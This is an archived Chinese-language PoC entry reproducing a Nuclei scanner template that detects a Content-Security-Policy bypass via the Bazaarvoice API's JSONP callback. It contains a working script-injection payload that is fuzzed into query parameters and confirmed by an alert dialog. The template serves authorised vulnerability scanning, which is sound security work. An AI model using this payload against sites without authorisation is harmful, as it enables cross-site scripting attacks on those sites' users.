---
title: 'bazaarvoice-api-csp-bypass: Content-Security-Policy Bypass - Bazaarvoice API'
cve: ''
severity: 中危
type: ''
vendor: ''
product: bazaarvoice-api-csp-bypass
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/bazaarvoice-api-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/UFJaOCqt6MHTNahcTUNoXDpHbUgjKMC3uTY_QHkVNssBmHYhlQtssAMbHqacs11E2ZtFvJrnfbA2X0ibtFCYKte03cX7TCvZdUAiT49kmab7RoG9KyB0X4c
references:
- https://docs.bazaarvoice.com/articles/ratings-reviews/csp-support-for-v2-applications
- https://developers.bazaarvoice.com/v1.0-ConversationsAPI/docs/security-imperatives
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://swisskyrepo.github.io/PayloadsAllTheThings/XSS%20Injection/4%20-%20CSP%20Bypass/
- https://developers.bazaarvoice.com/v1.0-ConversationsAPI/docs/best-practices
---

# bazaarvoice-api-csp-bypass: Content-Security-Policy Bypass - Bazaarvoice API

> 数据来源：[BiuPoC](https://poc.biu.life/ti/UFJaOCqt6MHTNahcTUNoXDpHbUgjKMC3uTY_QHkVNssBmHYhlQtssAMbHqacs11E2ZtFvJrnfbA2X0ibtFCYKte03cX7TCvZdUAiT49kmab7RoG9KyB0X4c) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：bazaarvoice-api-csp-bypass
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: bazaarvoice-api-csp-bypass

info:
  name: Content-Security-Policy Bypass - Bazaarvoice API
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,bazaarvoice-api,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "bazaarvoice.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: bazaarvoice_api_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://api.bazaarvoice.com/data/batch.json?passkey=e75powr7wqhg1ah5seu00zawf&callback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "bazaarvoice_api_csp_xss == true"
# digest: 4a0a0047304502201ca1e8642d7091b2eff9d3a9b945970a730867ecc5ec0f4e6168b430978628eb022100f8a526f2592e47ba088bfb61499449daa38ba77aec1e964077a661451431fc86:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_bazaarvoice-api-csp-bypass-content-security-policy-bypass-bazaarvoice-api.yaml`](../../pocs/2025/2025_bazaarvoice-api-csp-bypass-content-security-policy-bypass-bazaarvoice-api.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/bazaarvoice-api-csp-bypass.yaml
- https://docs.bazaarvoice.com/articles/ratings-reviews/csp-support-for-v2-applications
- https://developers.bazaarvoice.com/v1.0-ConversationsAPI/docs/security-imperatives
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://swisskyrepo.github.io/PayloadsAllTheThings/XSS%20Injection/4%20-%20CSP%20Bypass/
- https://developers.bazaarvoice.com/v1.0-ConversationsAPI/docs/best-practices
